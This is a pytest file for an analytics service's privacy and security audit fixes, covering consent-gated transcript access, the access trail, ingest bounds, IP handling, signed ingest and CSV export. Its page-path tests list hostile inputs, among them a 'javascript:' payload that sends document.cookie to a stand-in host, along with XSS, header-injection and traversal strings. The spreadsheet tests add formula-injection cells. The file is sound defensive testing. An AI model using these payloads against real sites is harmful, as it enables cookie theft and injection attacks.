"""The analytics audit's findings (AN-1 … AN-16), one class per finding.

Most of these go through the real ASGI stack — the router, its body-bounded
route class, the request middleware — with only the seams stubbed: who the
token belongs to, what the consent ledger says, and the database writes of the
access trail. Database behaviour (erasure SQL, session binding, the append-only
trail) is covered against a real Postgres in `test_analytics_privacy_e2e.py`.
"""
import asyncio
import hashlib
import hmac
import inspect
import json
import time

import pytest
from httpx import ASGITransport, AsyncClient
from pydantic import ValidationError

import main
import context
from analytics import RECORDER
from analytics.recorder import ActivityRecorder, Row, _clean_breadcrumbs
from analytics.settings import DEFAULTS

SECRET = "an-ingest-secret-that-is-long-enough-1234"


# ----------------------------------------------------------------- seams --
def _as(monkeypatch, sub="user-1", roles=("user",)):
    """Make every auth seam agree on who is calling."""
    import auth as auth_module
    import kutils

    # azp: since GW-6 only tokens issued to the platform's clients count.
    payload = {"sub": sub, "azp": "wisefood-ui", "realm_access": {"roles": list(roles)}, "preferred_username": sub}

    async def verify(token):
        return payload

    async def plausible(token):
        return True

    import tokencache

    monkeypatch.setattr(auth_module, "api_verify_token", verify)
    # GW-3: the middleware checks a token's signature against the realm's keys
    # before introspecting; there is no realm here.
    monkeypatch.setattr(tokencache, "plausible", plausible)
    monkeypatch.setattr(kutils, "current_user", lambda request: payload)
    monkeypatch.setattr(kutils, "get_user_by_token", lambda token: payload)
    # The request middleware caches what a token resolved to, so each identity
    # needs a token of its own or the previous test's caller is reused.
    global _TOKEN
    _TOKEN = _jwt_shaped(f"{sub}-{'-'.join(roles)}-{time.monotonic_ns()}")
    return payload


def _jwt_shaped(name: str) -> str:
    """A JWT-shaped placeholder: since GW-3 the gateway never resolves a bearer
    string that isn't header.payload.signature, so a plain test string would
    leave the caller anonymous."""
    import base64
    import json

    def seg(obj):
        return base64.urlsafe_b64encode(json.dumps(obj).encode()).rstrip(b"=").decode()

    return f"{seg({'alg': 'RS256', 'kid': 'k1'})}.{seg({'name': name})}.c2ln"


_TOKEN = _jwt_shaped("test-token")


def _consent(monkeypatch, allowed):
    from analytics.settings import CONSENT

    async def allowed_for(ids):
        return {i for i in ids if i in allowed}

    monkeypatch.setattr(CONSENT, "allowed_for", allowed_for)


@pytest.fixture
def trail(monkeypatch):
    """Capture access-trail writes instead of hitting the database."""
    from analytics import audit

    written = []

    async def write(row):
        written.append(row)
        return True

    monkeypatch.setattr(audit, "_write", write)

    async def record_many(action, targets, *, target_type, props=None, required=False):
        for target in targets:
            written.append({"action": action, "target_type": target_type, "target_id": target})
        return True

    monkeypatch.setattr(audit, "record_many", record_many)
    return written


@pytest.fixture
def recording(monkeypatch):
    """The live recorder, enabled but not draining, so its queue can be read."""
    monkeypatch.setattr(RECORDER, "_enabled", True)
    while not RECORDER._queue.empty():
        RECORDER._queue.get_nowait()
    yield RECORDER
    while not RECORDER._queue.empty():
        RECORDER._queue.get_nowait()


def _queued(rec):
    rows = []
    while not rec._queue.empty():
        rows.append(rec._queue.get_nowait())
    return rows


async def _call(method, path, *, json_body=None, content=None, headers=None):
    async with AsyncClient(
        transport=ASGITransport(app=main.api), base_url="http://t",
        headers={"Authorization": f"Bearer {_TOKEN}", **(headers or {})},
    ) as client:
        return await client.request(method, f"/api/v1/analytics{path}", json=json_body,
                                    content=content)


def run(coro):
    return asyncio.run(coro)


# ------------------------------------------------------------------ AN-1 --
class TestAN1ConversationsAreAdminOnlyAndConsentGated:
    def test_an_expert_cannot_read_or_export_what_was_said(self, monkeypatch):
        _as(monkeypatch, sub="expert-1", roles=("expert",))
        assert run(_call("GET", "/foodchat/conversations/c1")).status_code == 403
        assert run(_call("GET", "/foodchat/conversations.jsonl")).status_code == 403

    def test_a_conversation_without_research_consent_is_withheld_unread(self, monkeypatch, trail):
        from analytics import reports, transcripts

        _as(monkeypatch, sub="admin-1", roles=("admin",))

        async def owner(session_id):
            return {"events": 3, "user_id": "member-owner", "guest": False}

        async def nobody(ids):
            return set()

        async def must_not_read(session_id):
            raise AssertionError("FoodChat must not be asked for a withheld conversation")

        monkeypatch.setattr(reports, "conversation_owner", owner)
        monkeypatch.setattr(transcripts, "research_consenting", nobody)
        monkeypatch.setattr(reports, "conversation_transcript", must_not_read)
        response = run(_call("GET", "/foodchat/conversations/c1"))
        assert response.status_code == 200, response.text
        body = response.json()["result"]
        assert body["withheld"] is True and body["transcript"] is None
        assert "agreed" in body["reason"]
        assert [row["action"] for row in trail] == ["expert.conversation_withheld"]

    def test_a_guest_conversation_is_never_shown(self, monkeypatch, trail):
        from analytics import reports

        _as(monkeypatch, sub="admin-1", roles=("admin",))

        async def owner(session_id):
            return {"events": 3, "user_id": "g1", "guest": True}

        monkeypatch.setattr(reports, "conversation_owner", owner)
        body = run(_call("GET", "/foodchat/conversations/c1")).json()["result"]
        assert body["withheld"] and "Guest" in body["reason"]

    def test_unknown_owner_means_no(self, monkeypatch, trail):
        from analytics import reports

        _as(monkeypatch, sub="admin-1", roles=("admin",))

        async def owner(session_id):
            return {"events": 3, "user_id": None, "guest": False}

        monkeypatch.setattr(reports, "conversation_owner", owner)
        body = run(_call("GET", "/foodchat/conversations/c1")).json()["result"]
        assert body["withheld"]

    def test_a_consenting_conversation_is_read_after_the_trail_is_written(self, monkeypatch, trail):
        from analytics import reports, transcripts

        _as(monkeypatch, sub="admin-1", roles=("admin",))
        order = []

        async def owner(session_id):
            return {"events": 3, "user_id": "owner-1", "guest": False}

        async def consenting(ids):
            return set(ids)

        async def no_guests(ids):
            return set()

        async def read(session_id):
            order.append(("read", len(trail)))
            return {"session_id": session_id, "available": True, "transcript": {"messages": []}}

        monkeypatch.setattr(reports, "conversation_owner", owner)
        monkeypatch.setattr(transcripts, "research_consenting", consenting)
        monkeypatch.setattr(transcripts, "_guests", no_guests)
        monkeypatch.setattr(reports, "conversation_transcript", read)
        response = run(_call("GET", "/foodchat/conversations/c1"))
        assert response.status_code == 200, response.text
        assert response.json()["result"]["available"] is True
        # The read was on the trail before FoodChat was asked.
        assert trail[0]["action"] == "expert.conversation_read"
        assert order == [("read", 1)]

    def test_the_read_is_refused_if_the_trail_cannot_be_written(self, monkeypatch):
        from analytics import audit, reports, transcripts

        _as(monkeypatch, sub="admin-1", roles=("admin",))

        async def owner(session_id):
            return {"events": 3, "user_id": "owner-1", "guest": False}

        async def consenting(ids):
            return set(ids)

        async def no_guests(ids):
            return set()

        async def broken(row):
            return False

        async def must_not_read(session_id):
            raise AssertionError("served without a trail")

        monkeypatch.setattr(reports, "conversation_owner", owner)
        monkeypatch.setattr(transcripts, "research_consenting", consenting)
        monkeypatch.setattr(transcripts, "_guests", no_guests)
        monkeypatch.setattr(audit, "_write", broken)
        monkeypatch.setattr(reports, "conversation_transcript", must_not_read)
        assert run(_call("GET", "/foodchat/conversations/c1")).status_code == 503

    def test_guest_conversations_are_never_exported(self, monkeypatch, trail):
        _as(monkeypatch, sub="admin-1", roles=("admin",))
        response = run(_call("GET", "/foodchat/conversations.jsonl?who=guests"))
        assert response.status_code == 422

    def test_an_export_keeps_only_consenting_signed_in_conversations(self, monkeypatch):
        from analytics import transcripts

        async def consenting(ids):
            return {"yes"} & set(ids)

        async def no_guests(ids):
            return set()

        monkeypatch.setattr(transcripts, "research_consenting", consenting)
        monkeypatch.setattr(transcripts, "_guests", no_guests)
        rows = [
            {"conversation_id": "a", "user_id": "yes", "who": "signed_in"},
            {"conversation_id": "b", "user_id": "no", "who": "signed_in"},
            {"conversation_id": "c", "user_id": None, "who": "signed_in"},
            {"conversation_id": "d", "user_id": "yes", "who": "guest"},
        ]
        kept, withheld = run(transcripts.filter_readable(rows))
        assert [row["conversation_id"] for row in kept] == ["a"]
        assert withheld == 3

    def test_research_consent_is_read_from_the_ledger(self, monkeypatch):
        """Silence is no; a later withdrawal beats an earlier grant."""
        import consents
        from datetime import datetime, timedelta, timezone

        from analytics import transcripts

        now = datetime.now(timezone.utc)

        async def latest(user_ids, kinds):
            return {
                ("granted", "research"): {"granted_at": now},
                ("withdrew", "research"): {"granted_at": now - timedelta(days=2)},
                ("withdrew", "research_opt_out"): {"granted_at": now - timedelta(days=1)},
            }

        monkeypatch.setattr(consents, "latest_rows", latest)
        found = run(transcripts.research_consenting(["granted", "withdrew", "silent"]))
        assert found == {"granted"}

    def test_chat_feedback_context_is_admin_only_and_consent_gated(self, monkeypatch, trail):
        from analytics import reports

        async def record(feedback_id):
            return {"id": feedback_id, "target_type": "chat_message", "target_id": "5",
                    "user_id": "owner-1"}

        async def must_not_read(feedback_id):
            raise AssertionError("excerpt read for a non-admin")

        monkeypatch.setattr(reports, "feedback_record", record)
        monkeypatch.setattr(reports, "feedback_context", must_not_read)
        _as(monkeypatch, sub="expert-1", roles=("expert",))
        body = run(_call("GET", "/feedback/7/context")).json()["result"]
        assert body["withheld"] and "administrators" in body["reason"]

    def test_transcript_ids_are_quoted_into_foodchat_paths(self, monkeypatch):
        from analytics import reports
        from backend.foodchat import FOODCHAT

        seen = []

        async def get(endpoint, *args, **kwargs):
            seen.append(endpoint)
            return {"messages": []}

        monkeypatch.setattr(FOODCHAT, "review_get", get)
        run(reports.conversation_transcript("abc:1"))
        assert seen == ["/foodchat/review/sessions/abc%3A1/transcript"]


# ------------------------------------------------------------------ AN-2 --
class TestAN2PagePathsAreSameOriginOnly:
    @pytest.mark.parametrize("value", [
        "javascript:fetch('//x.example/'+document.cookie)",
        "JavaScript:alert(1)",
        "data:text/html,<script>alert(1)</script>",
        "https://evil.example/app/x",
        "//evil.example/app/x",
        "/app//evil.example",
        "/app/../rest/api/v1/analytics/export.csv",
        "/app/x\nSet-Cookie: a",
        "/app/x\"onload=alert(1)",
        "/elsewhere/x",
        "/app/x?q=private",
    ])
    def test_anything_but_a_path_under_the_app_is_refused(self, value):
        from schemas import InteractionIn

        with pytest.raises(ValidationError):
            InteractionIn(path="/recipe-wrangler/[id]", page_path=value)

    def test_a_real_page_is_accepted(self):
        from schemas import InteractionIn

        event = InteractionIn(path="/recipe-wrangler/[id]", page_path="/app/recipe-wrangler/42")
        assert event.page_path == "/app/recipe-wrangler/42"

    def test_a_share_token_never_reaches_storage(self):
        from schemas import InteractionIn

        event = InteractionIn(path="/shared/[token]", page_path="/app/shared/s3cr3t-T0KEN")
        assert event.page_path == "/app/shared/[token]"

    def test_the_base_path_is_configurable(self, monkeypatch):
        from schemas import safe_page_path

        monkeypatch.setenv("ANALYTICS_UI_BASE_PATH", "/")
        assert safe_page_path("/recipes/1") == "/recipes/1"
        monkeypatch.setenv("ANALYTICS_UI_BASE_PATH", "/app")
        assert safe_page_path("/recipes/1") is None

    def test_rows_stored_before_the_check_never_reach_the_frame(self):
        from analytics.reports import _safe_example

        assert _safe_example("javascript:alert(1)") is None
        assert _safe_example("/app/foodchat") == "/app/foodchat"

    def test_the_endpoint_refuses_the_batch(self, monkeypatch):
        _as(monkeypatch)
        response = run(_call("POST", "/interactions", json_body={"events": [
            {"path": "/recipe-wrangler/[id]", "kind": "rage", "page_path": "javascript:alert(1)"}
        ]}))
        assert response.status_code == 422


# ------------------------------------------------------------------ AN-3 --
class TestAN3IngestIsBounded:
    def test_a_huge_breadcrumb_is_refused_at_the_door(self):
        from schemas import ClientErrorIn

        with pytest.raises(ValidationError):
            ClientErrorIn(kind="error", breadcrumbs=[{"type": "x", "data": ["y" * 5000]}])
        with pytest.raises(ValidationError):
            ClientErrorIn(kind="error", breadcrumbs=[{"type": "x", "data": "z" * 1500}] * 20)

    def test_a_real_trail_is_accepted(self):
        from schemas import ClientErrorIn

        crumbs = [{"t": "2026-12-24T10:00:00Z", "type": "nav", "data": {"path": "/recipes/[id]"}}] * 20
        assert len(ClientErrorIn(kind="error", breadcrumbs=crumbs).breadcrumbs) == 20

    def test_non_string_values_are_bounded_when_stored(self):
        nested = {"type": "x", "data": {"deep": [[["a" * 500] * 50] * 50]}, "list": list(range(500))}
        cleaned = _clean_breadcrumbs([nested])
        assert len(json.dumps(cleaned)) <= 1100
        assert cleaned[0]["type"] == "x"

    def test_a_declared_oversized_body_is_refused_before_reading(self, monkeypatch):
        _as(monkeypatch)
        from analytics import ingest_guard

        too_big = b'{"events":[' + b" " * (ingest_guard.INGEST_MAX_BYTES + 10) + b"]}"
        response = run(_call("POST", "/events", content=too_big,
                             headers={"content-type": "application/json"}))
        assert response.status_code == 413
        assert response.json()["code"] == "request/too_large"

    def test_a_streamed_oversized_body_is_cut_off(self, monkeypatch):
        _as(monkeypatch)
        from analytics import ingest_guard

        async def chunks():
            for _ in range(ingest_guard.ERRORS_MAX_BYTES // 65536 + 2):
                yield b" " * 65536

        response = run(_call("POST", "/errors", content=chunks(),
                             headers={"content-type": "application/json"}))
        assert response.status_code == 413

    def test_the_signed_ingest_is_bounded_before_its_signature_is_checked(self, monkeypatch):
        monkeypatch.setenv("ANALYTICS_INGEST_SECRET", SECRET)
        from analytics import ingest_guard

        body = b" " * (ingest_guard.INTERNAL_MAX_BYTES + 1)
        response = run(_call("POST", "/internal/events", content=body,
                             headers={"content-type": "application/json"}))
        assert response.status_code == 413

    def test_bytes_are_charged_as_well_as_rows(self):
        from analytics.ingest_limit import IngestLimiter

        limiter = IngestLimiter(rows_per_minute=6000, burst=6000, bytes_per_minute=60_000,
                                burst_bytes=100_000, daily_bytes=10**9)
        assert limiter.check("u", 1, 90_000)[0] is True
        allowed, retry = limiter.check("u", 1, 90_000)
        assert allowed is False and retry >= 1

    def test_a_daily_budget_per_identity_and_per_address(self):
        from analytics.ingest_limit import IngestLimiter

        limiter = IngestLimiter(bytes_per_minute=10**9, burst_bytes=10**9,
                                daily_bytes=1000, daily_bytes_guest=100, daily_bytes_per_ip=1500)
        assert limiter.check("guest", 1, 90, guest=True)[0]
        assert not limiter.check("guest", 1, 20, guest=True)[0]
        assert limiter.check("a", 1, 900, ip="1.2.3.4")[0]
        assert not limiter.check("a", 1, 200, ip="1.2.3.4")[0]
        # Another identity behind the same address shares the address budget.
        assert limiter.check("b", 1, 500, ip="1.2.3.4")[0]
        assert not limiter.check("c", 1, 200, ip="1.2.3.4")[0]


# ------------------------------------------------------------------ AN-4 --
class TestAN4Addresses:
    def test_prefix_by_default_none_and_full_on_request(self, monkeypatch):
        from analytics.device import ip_mode, truncate_ip

        monkeypatch.delenv("ANALYTICS_IP_MODE", raising=False)
        monkeypatch.delenv("ANALYTICS_KEEP_FULL_IP", raising=False)
        assert ip_mode() == "prefix"
        assert truncate_ip("81.4.127.66") == "81.4.127.0/24"
        monkeypatch.setenv("ANALYTICS_IP_MODE", "none")
        assert truncate_ip("81.4.127.66") is None
        monkeypatch.setenv("ANALYTICS_IP_MODE", "full")
        assert truncate_ip("81.4.127.66") == "81.4.127.66"
        monkeypatch.delenv("ANALYTICS_IP_MODE")
        monkeypatch.setenv("ANALYTICS_KEEP_FULL_IP", "true")
        assert ip_mode() == "full"

    def test_no_device_row_and_so_no_address_without_consent(self, monkeypatch):
        rec = ActivityRecorder(queue_max=10)
        _consent(monkeypatch, allowed=set())
        batch = [Row("client_session", {"session_id": "k3f9-2xa7-mm4q", "user_id": "u1",
                                         "ip_prefix": "81.4.127.66", "user_agent": "UA"})]
        run(rec._apply_consent(batch))
        assert batch[0].table == "_dropped"

    def test_a_client_cannot_choose_its_own_address(self, monkeypatch):
        """The gateway's rule (GW-9): the socket peer, and the forwarded chain
        only through trusted proxies, read from the right."""
        from types import SimpleNamespace

        from analytics.device import request_ip

        monkeypatch.delenv("TRUSTED_PROXY_CIDRS", raising=False)
        monkeypatch.delenv("TRUSTED_PROXY_HOPS", raising=False)

        def request(peer, xff=None):
            headers = {"x-forwarded-for": xff} if xff else {}
            return SimpleNamespace(client=SimpleNamespace(host=peer), headers=headers)

        # Straight from the internet: the header is not read at all.
        assert request_ip(request("198.51.100.7", "1.2.3.4")) == "198.51.100.7"
        # Through the ingress: the hop the ingress appended, not the one the
        # client wrote at the left.
        assert request_ip(request("10.42.0.5", "1.2.3.4, 203.0.113.9")) == "203.0.113.9"
        assert request_ip(request("10.42.0.5", "203.0.113.9, 10.42.0.9")) == "203.0.113.9"
        monkeypatch.setenv("TRUSTED_PROXY_HOPS", "1")
        assert request_ip(request("10.42.0.5", "1.2.3.4, 203.0.113.9")) == "203.0.113.9"

    def test_it_defers_to_the_gateway_module_once_merged(self):
        from analytics import device

        source = inspect.getsource(device.request_ip)
        assert "from clientip import client_ip" in source


# ------------------------------------------------------------------ AN-5 --
class TestAN5TypedTextNeedsConsentAndTheSwitch:
    def _search(self):
        return Row("search_query", {"user_id": "u1", "raw_query": "Coeliac Diet",
                                    "normalized_query": "coeliac diet", "query_hash": "h"})

    def test_without_consent_both_spellings_go_and_the_hash_stays(self, monkeypatch):
        rec = ActivityRecorder(queue_max=10)
        _consent(monkeypatch, allowed=set())
        batch = [self._search()]
        run(rec._apply_consent(batch))
        values = batch[0].values
        assert values["raw_query"] is None and values["normalized_query"] is None
        assert values["query_hash"] == "h"

    def test_with_consent_but_the_switch_off_the_text_goes_too(self, monkeypatch):
        import analytics.recorder as recorder_module

        rec = ActivityRecorder(queue_max=10)
        _consent(monkeypatch, allowed={"u1"})

        class Off:
            def captures(self, capability):
                return capability != "raw_query_text"

        monkeypatch.setattr(recorder_module, "SETTINGS", Off())
        event = Row("event", {"user_id": "u1", "props": {"q": "coeliac", "count": 3}})
        batch = [self._search(), event]
        run(rec._apply_consent(batch))
        assert batch[0].values["normalized_query"] is None
        assert batch[0].values["user_id"] == "u1"
        assert batch[1].values["props"] == {"count": 3}

    def test_service_query_text_is_bounded(self, recording):
        recording.record_search(surface="qa", app="foodscholar", raw_query="x" * 5000)
        (row,) = _queued(recording)
        assert len(row.values["raw_query"]) == 512


# ------------------------------------------------------------------ AN-6 --
class TestAN6TheTrailCannotBeSwitchedOffByTheReader:
    def test_a_privileged_event_reaches_the_trail_whatever_the_switches(self, monkeypatch):
        from analytics import audit
        import analytics.recorder as recorder_module

        scheduled = []
        monkeypatch.setattr(audit, "record_soon", lambda action, props=None: scheduled.append(action))

        class Paused:
            def collecting(self, app):
                return False

            def captures(self, capability):
                return False

            def get(self, key, default=None):
                return default

        monkeypatch.setattr(recorder_module, "SETTINGS", Paused())
        rec = ActivityRecorder(queue_max=10)
        rec._enabled = True
        rec.record_event("expert.session_reviewed", app="console", props={"session_id": "s"})
        assert scheduled == ["expert.session_reviewed"]
        # ...while the activity row itself was dropped by the pause.
        assert rec._queue.qsize() == 0

    def test_a_service_cannot_mint_trail_rows(self, monkeypatch):
        from analytics import audit

        scheduled = []
        monkeypatch.setattr(audit, "record_soon", lambda action, props=None: scheduled.append(action))
        rec = ActivityRecorder(queue_max=10)
        rec._enabled = True
        rec.record_event("expert.x", app="console", identity={"user_id": "someone"})
        assert scheduled == []

    def test_the_actor_is_kept_whatever_their_consent(self):
        from analytics import audit

        tokens = context.bind(request_id="r1", user_sub="expert-1", user_roles=["expert"])
        try:
            row = audit._row("expert.session_reviewed", props={"session_id": "abc"})
        finally:
            context.reset(tokens)
        assert row["actor_id"] == "expert-1" and row["actor_roles"] == ["expert"]
        assert (row["target_type"], row["target_id"]) == ("session", "abc")

    def test_only_required_reads_ignore_the_switch(self, monkeypatch, trail):
        from analytics import audit
        from analytics.settings import SETTINGS

        monkeypatch.setattr(SETTINGS, "_values", {**DEFAULTS, "audit.privileged_access": False})
        assert run(audit.record("expert.users_reviewed")) is False
        assert run(audit.record("expert.conversation_read", required=True)) is True
        assert run(audit.record("admin.settings_changed")) is True
        assert [row["action"] for row in trail] == ["expert.conversation_read", "admin.settings_changed"]

    def test_a_settings_change_is_on_the_trail_before_it_applies(self, monkeypatch, trail):
        from analytics.settings import SETTINGS

        _as(monkeypatch, sub="admin-1", roles=("admin",))
        seen_at_put = []

        async def put(key, value, actor):
            seen_at_put.append([row["action"] for row in trail])

        async def refresh():
            return dict(DEFAULTS)

        monkeypatch.setattr(SETTINGS, "put", put)
        monkeypatch.setattr(SETTINGS, "refresh_if_stale", refresh)
        response = run(_call("PUT", "/settings/apps", json_body={"value": {"console": False}}))
        assert response.status_code == 200, response.text
        assert seen_at_put == [["admin.settings_changed"]]
        assert trail[0]["props"]["key"] == "apps"

    def test_turning_the_trail_off_is_refused_if_it_cannot_be_recorded(self, monkeypatch):
        from analytics import audit
        from analytics.settings import SETTINGS

        _as(monkeypatch, sub="admin-1", roles=("admin",))

        async def broken(row):
            return False

        async def put(key, value, actor):
            raise AssertionError("applied without a record")

        monkeypatch.setattr(audit, "_write", broken)
        monkeypatch.setattr(SETTINGS, "put", put)
        response = run(_call("PUT", "/settings/audit.privileged_access", json_body={"value": False}))
        assert response.status_code == 503


# ------------------------------------------------------------------ AN-7 --
class TestAN7BrowsersCannotReportFoodChatFacts:
    def test_plan_facts_from_a_browser_are_dropped(self, monkeypatch, recording):
        _as(monkeypatch)
        _consent(monkeypatch, allowed={"user-1"})
        response = run(_call("POST", "/events", json_body={"events": [
            {"type": "chat.plan_generated", "app": "foodchat", "props": {"session_id": "forged"}},
            {"type": "chat.plan_saved", "app": "foodchat", "props": {"session_id": "forged"}},
            {"type": "page.view", "app": "platform", "props": {"path": "/foodchat"}},
        ]}))
        assert response.status_code == 200, response.text
        assert response.json()["result"]["accepted"] == 1
        assert [row.values["event_type"] for row in _queued(recording)] == ["page.view"]

    def test_they_are_no_longer_in_the_browser_allowlist(self):
        from schemas import CLIENT_EVENT_TYPES, SERVER_OWNED_EVENT_TYPES

        assert not (CLIENT_EVENT_TYPES & SERVER_OWNED_EVENT_TYPES)


# ------------------------------------------------------------------ AN-8 --
class TestAN8ErasureUnlinks:
    def test_every_session_table_is_rekeyed_and_request_ids_go(self):
        from erasure import _ANONYMISE, _SESSION_TABLES

        assert set(_SESSION_TABLES) <= set(_ANONYMISE)
        for table in ("event", "search_query", "llm_usage", "feedback", "client_error"):
            assert "request_id = NULL" in _ANONYMISE[table], table
        assert "normalized_query = NULL" in _ANONYMISE["search_query"]
        assert "page_path = NULL" in _ANONYMISE["ui_interaction"]

    def test_withdrawing_analytics_consent_anonymises(self):
        from routers import users

        for handler in (users.api_set_my_analytics_consent, users.api_set_my_consent_purpose):
            assert "_withdraw_analytics(user_id)" in inspect.getsource(handler)


# ------------------------------------------------------------------ AN-9 --
class TestAN9NoTrackingWithoutConsent:
    @pytest.mark.parametrize("path,body", [
        ("/events", {"events": [{"type": "page.view", "props": {"path": "/x"}}]}),
        ("/session", {"session_id": "k3f9-2xa7-mm4q"}),
        ("/vitals", {"events": [{"path": "/x", "metric": "LCP", "value": 1200}]}),
        ("/interactions", {"events": [{"path": "/x", "kind": "click"}]}),
    ])
    def test_tracking_streams_are_dropped_without_consent(self, monkeypatch, recording, path, body):
        _as(monkeypatch)
        _consent(monkeypatch, allowed=set())
        response = run(_call("POST", path, json_body=body))
        assert response.status_code == 200, response.text
        assert response.json()["result"].get("consent") is False
        assert _queued(recording) == []

    def test_unconsented_rows_lose_their_session_reference(self, monkeypatch):
        rec = ActivityRecorder(queue_max=10)
        _consent(monkeypatch, allowed=set())
        batch = [Row("event", {"user_id": None, "client_session_id": "k3f9-2xa7-mm4q", "props": {}})]
        run(rec._apply_consent(batch))
        assert batch[0].values["client_session_id"] is None

    def test_accepting_the_terms_records_only_what_was_ticked(self):
        from schemas import ConsentAcceptance

        assert ConsentAcceptance(version="2.0").purposes == []
        assert ConsentAcceptance(version="2.0", purposes=["analytics"]).purposes == ["analytics"]
        with pytest.raises(ValidationError):
            ConsentAcceptance(version="2.0", purposes=["marketing"])

    def test_the_accept_route_uses_the_choices(self):
        from routers import users

        source = inspect.getsource(users.api_accept_my_consents)
        assert "body.purposes" in source


# ----------------------------------------------------------------- AN-10 --
class TestAN10ReportsAreBounded:
    def test_paging_has_a_floor_under_it(self):
        from analytics.reports import MAX_OFFSET, _page

        assert _page(50, 10**9, 50, 1000) == (50, MAX_OFFSET)
        assert _page(50, "junk", 50, 1000) == (50, 0)

    def test_reports_run_on_a_pool_with_a_statement_timeout(self):
        from analytics import db

        source = inspect.getsource(db.report_session_factory)
        assert "statement_timeout" in source
        import analytics.reports as reports

        assert "POSTGRES_ASYNC_SESSION_FACTORY" not in inspect.getsource(reports.foodchat_conversations)

    def test_the_conversation_list_is_time_bounded(self):
        import analytics.reports as reports

        source = inspect.getsource(reports.foodchat_conversations)
        assert "event.occurred_at >= lookback" in source
        assert "FeedbackRecord.occurred_at >= lookback" in source

    def test_exports_are_capped_per_person_per_day(self):
        from exceptions import RateLimitError
        from routers.analytics import _ExportQuota

        quota = _ExportQuota()
        quota.spend("a", "transcript", 2)
        quota.spend("a", "transcript", 2)
        with pytest.raises(RateLimitError):
            quota.spend("a", "transcript", 2)
        quota.spend("b", "transcript", 2)


# ----------------------------------------------------------------- AN-11 --
def _sign(body: bytes, issued_at=None) -> str:
    issued_at = int(time.time()) if issued_at is None else issued_at
    digest = hmac.new(SECRET.encode(), f"{issued_at}|".encode() + body, hashlib.sha256).hexdigest()
    return f"{issued_at}.{digest}"


class TestAN11SignedIngest:
    def test_a_signed_request_is_accepted_once(self, monkeypatch, recording):
        from analytics.ingest_guard import REPLAYS

        REPLAYS.clear()
        monkeypatch.setenv("ANALYTICS_INGEST_SECRET", SECRET)
        body = json.dumps({"events": [{"kind": "event", "type": "chat.turn", "app": "foodchat",
                                       "props": {"session_id": "s1"}}]}).encode()
        headers = {"X-WiseFood-Analytics-Signature": _sign(body),
                   "content-type": "application/json"}
        first = run(_call("POST", "/internal/events", content=body, headers=headers))
        second = run(_call("POST", "/internal/events", content=body, headers=headers))
        assert first.status_code == 200, first.text
        assert second.status_code == 401

    def test_a_service_cannot_report_the_platforms_own_records(self, monkeypatch, recording):
        from analytics.ingest_guard import REPLAYS, internal_type_allowed

        REPLAYS.clear()
        for refused in ("expert.conversation_read", "admin.settings_changed", "http.request",
                        "made.up", "chat", "chat.turn" + "x" * 80):
            assert not internal_type_allowed(refused), refused
        for allowed in ("chat.turn", "chat.plan_generated", "qa.answered", "search.performed"):
            assert internal_type_allowed(allowed), allowed

        monkeypatch.setenv("ANALYTICS_INGEST_SECRET", SECRET)
        body = json.dumps({"events": [
            {"kind": "event", "type": "expert.conversation_read", "user_id": "victim"},
            {"kind": "event", "type": "chat.turn", "app": "foodchat"},
        ]}).encode()
        response = run(_call("POST", "/internal/events", content=body, headers={
            "X-WiseFood-Analytics-Signature": _sign(body), "content-type": "application/json"}))
        assert response.json()["result"]["accepted"] == 1
        assert [row.values["event_type"] for row in _queued(recording)] == ["chat.turn"]


# ----------------------------------------------------------------- AN-13 --
class TestAN13SessionsBelongToOnePerson:
    def test_only_session_references_a_client_mints_are_accepted(self):
        from schemas import ClientSessionIn

        ClientSessionIn(session_id="k3f9-2xa7-mm4q")
        ClientSessionIn(session_id="0123456789ab")
        for bad in ("victim", "../x", "K3F9-2XA7-MM4Q", "k3f9-2xa7-lm4q"):
            with pytest.raises(ValidationError):
                ClientSessionIn(session_id=bad)

    def test_a_row_in_someone_elses_session_loses_the_reference(self, monkeypatch):
        rec = ActivityRecorder(queue_max=10)
        _consent(monkeypatch, allowed={"owner", "intruder"})

        async def owners(ids):
            return {"k3f9-2xa7-mm4q": "owner"}

        monkeypatch.setattr(rec, "_session_owners", owners)
        batch = [
            Row("event", {"user_id": "intruder", "client_session_id": "k3f9-2xa7-mm4q", "props": {}}),
            Row("event", {"user_id": "owner", "client_session_id": "k3f9-2xa7-mm4q", "props": {}}),
            Row("client_session", {"user_id": "intruder", "session_id": "k3f9-2xa7-mm4q"}),
        ]
        run(rec._apply_consent(batch))
        assert batch[0].values["client_session_id"] is None
        assert batch[1].values["client_session_id"] == "k3f9-2xa7-mm4q"
        assert batch[2].table == "_dropped"

    def test_identity_address_and_agent_are_never_overwritten(self):
        source = inspect.getsource(ActivityRecorder._upsert_sessions)
        assert '("user_id", "member_id", "ip_prefix", "user_agent")' in source
        assert "table.c.user_id == statement.excluded.user_id" in source


# ----------------------------------------------------------------- AN-15 --
class TestAN15SpreadsheetCells:
    @pytest.mark.parametrize("value", [
        ["=HYPERLINK(\"http://x\")", "b"],
        {"=cmd": "x"},
        "  =1+1",
        "\u00a0@SUM(A1)",
        "-2+3",
        "|calc",
    ])
    def test_formulas_are_neutralised_after_joining(self, value):
        from routers.analytics import _csv_cell

        assert str(_csv_cell(value)).startswith("'")

    def test_numbers_stay_numbers(self):
        from routers.analytics import _csv_cell

        assert _csv_cell(-3) == -3 and _csv_cell(2.5) == 2.5

    def test_the_people_export_is_for_admins_and_carries_no_sign_in_name(self, monkeypatch, trail):
        import analytics.reports as reports

        async def users(**kwargs):
            return {"users": [{"user_id": "u", "username": "a@example.org", "display_name": "A"}]}

        monkeypatch.setattr(reports, "user_activity", users)
        _as(monkeypatch, sub="expert-1", roles=("expert",))
        assert run(_call("GET", "/export.csv?report=users")).status_code == 403
        _as(monkeypatch, sub="admin-1", roles=("admin",))
        response = run(_call("GET", "/export.csv?report=users"))
        assert response.status_code == 200
        assert "a@example.org" not in response.text and "username" not in response.text


# ----------------------------------------------------------------- AN-16 --
class TestAN16Retention:
    def test_feedback_reviews_groups_and_the_trail_are_covered(self):
        import analytics.reports as reports

        source = inspect.getsource(reports.apply_retention)
        for name in ('"feedback"', '"expert_review"', '"error_group"', "privileged_access"):
            assert name in source, name

    def test_the_trail_is_kept_at_least_a_year(self, monkeypatch):
        from analytics.reports import _audit_retention_days

        monkeypatch.setenv("ANALYTICS_AUDIT_RETENTION_DAYS", "30")
        assert _audit_retention_days() == 366
        monkeypatch.delenv("ANALYTICS_AUDIT_RETENTION_DAYS")
        assert _audit_retention_days() == 730
